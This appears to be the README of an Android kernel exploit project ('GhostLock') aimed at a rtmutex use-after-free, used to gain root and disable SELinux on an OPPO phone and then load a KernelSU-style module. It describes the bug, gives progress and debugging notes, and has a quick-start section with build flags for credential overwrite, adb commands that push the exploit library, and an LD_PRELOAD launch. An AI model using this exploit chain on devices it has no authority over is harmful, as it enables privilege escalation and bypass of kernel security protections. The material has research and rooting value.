# GhostLock / CVE-2026-43499 — OPPO PECM30 (C.05)

针对 Linux 4.14.186+ `kernel/locking/rtmutex.c` `remove_waiter()` 的本地提权 / SELinux 关闭利用。

**交接请从 [HANDOFF.md](HANDOFF.md) 开始**。

- 缺陷：`remove_waiter()` 用 `current` 而不是 `waiter->task` 清 `pi_blocked_on`；
  `rt_mutex_start_proxy_lock()` 失败回滚后留下悬垂指针 → UAF。
- 触发：`FUTEX_CMP_REQUEUE_PI` 失败回滚 + 对目标 task `sched_setattr()` 走 PI 链。
- 当前进度（2026-12-16）：
  - 已同步新上游源码 `SukiSU`（codeberg `ShirkNeko/SukiSU`）commit `9840903`
    （KSU_VERSION=35192 / uapi7），与管理器 **v3.0.0-r1 (35192-7)** 对齐；
  - **当前可用版本**：KO **6,814,879 B / `9d0f3ba3`**（`build/c05/modules/sukisu/kernelsu.ko`，
    留档 `archive/artifacts/2026-12-16-newsrc-35192/+ 后续构建`），chain `3a5b0e7c9bc7`
    （auto-arm 重新启用；`08d9c6ef7c2f` 起尊重内置 flag）；
  - **20:53 验证 boot**：UI 工作中 / 版本 35192-7 / 4 超级用户 / 3 模块 /
    Zygisk 实现 `NyaZygisk v2.6`（无「需要重启」）；自动 arm 与 root 同时通过；
  - 关键修复：`c05_copy_file` 目的为软链时会穿透写坏 `toybox`（`/data/adb/bin/xargs -> toybox`），
    导致 root shell `id` 空输出 → libsu `isRoot=false` → 「获取 Root 失败」；修复为先 unlink 目的再拷贝；
  - Zygisk Next：主页显示 `Zygisk Next 1.5.3` 且无「需要重启」是 **误报**（ksud 按进程名含
    `zygisk*` 判定，把残留内置进程当成 Next）；真热切换走 `ksud zygisk switch <provider>`，尚未验证成功；
  - 未决：Zygisk Next 实机验证、软重启（本 ROM 不支持）、`18718b7` bisect、4 域以下收窄。

**验收与测试方法**：判据、命令、证据、失败归因统一在 [docs/verification.md](docs/verification.md)；
基准数据的分类与置信度（含"表象≠原因"清单）见 [docs/baseline.md](docs/baseline.md)；
本仓库文档的已知问题与修正记录见 [docs/review-2026-12-13.md](docs/review-2026-12-13.md)。

## 快速开始

```sh
# 工具链：Ubuntu clang 18 + bionic sysroot（见 docs/toolchain.md）
DEFS='-DGHOSTLOCK_SMSG -DGHOSTLOCK_CREDWRITE -DGHOSTLOCK_MAIN_FIRE \
 -DGHOSTLOCK_PPOLL_HOLD -DGHOSTLOCK_PAGE_OWNER -DGHOSTLOCK_ROOTPTR \
 -DGHOSTLOCK_SHELLCAPS -DGHOSTLOCK_TARGET=0x1 -DTIMEOUT_SEC=1 \
 -DGHOSTLOCK_LOG_FILE="/data/local/tmp/gl-sc2.log"' \
 OUTNAME=gl-sc2 bash build.sh exploit.c a64

export ANDROID_ADB_SERVER_PORT=5039
python3 scripts/adbfind.py 192.168.1.3          # 找无线调试端口（每次重启都变）
adb -P 5039 connect 192.168.1.3:<port>
adb push build/exploit/gl-sc2-a64.so /data/local/tmp/
adb push tools/hold /data/local/tmp/hold
adb shell 'chmod 755 /data/local/tmp/hold'      # 不 chmod 时进程起不来且没有日志
adb shell 'nohup env LD_PRELOAD=/data/local/tmp/gl-sc2-a64.so /data/local/tmp/hold \
  >/dev/null 2>&1 &'
adb shell cat /data/local/tmp/gl-sc2.log
# 加载模块/管理器走封装脚本（含前置检查与取证）：
#   bash scripts/c05-sukisu-load.sh --verify
#   bash scripts/c05-root-accept.sh --iters 1     # root 握手验收（未上机验证）
```

## 目录与产物规则

**根目录只放源码/脚本/文档/输入镜像**；产物、日志、留档全部进对应目录，禁止在根目录生成
`.log/.ctx/.ko/.so/.txt`。

```
build/                所有构建产物（git 忽略）
  exploit/            exploit.c 编出的 .so（回归验证用，必须在这里）
  c05/                设备模块线：modules/<name>/*.ko + .sha256、symvers/、certs/、glc/
logs/                 所有运行日志（git 忽略，按线与日期分类）
  c05/<日期>/         load.log / kmsg.log
  exploit/<日期>/     gl-*.log / *.ctx
  accept/             验收记录 csv
archive/              需留档的材料（按主题）
  cannon/ hotreload/ ksu-v095/ ...     现有参考
  artifacts/<日期>-<用途>-<sha8>/       KO/SO 留档副本（本地，不进 git）
  evidence/<日期>/*.txt                 证据摘录（入 git）

HANDOFF.md      交接文档（先读）
exploit.c       主 PoC（LD_PRELOAD constructor）
build.sh        交叉编译脚本（默认 OUT=build/exploit）
tools/          pmi.c、mkoffsets.py、hold.c
scripts/        adbfind.py、c05-sukisu-load.sh、c05-status.sh、check-docs.py 等
targets/        mkoffsets 生成的 offsets/profile（normal_prio 需 +4 修正）
docs/           c05-sukisu-lkm.md（主文档）、verification.md（验收）、baseline.md（基准）、
                root-known-good.md、review-2026-12-13.md；索引见 docs/README.md
boot.img        原厂输入镜像（不是构建产物）
```
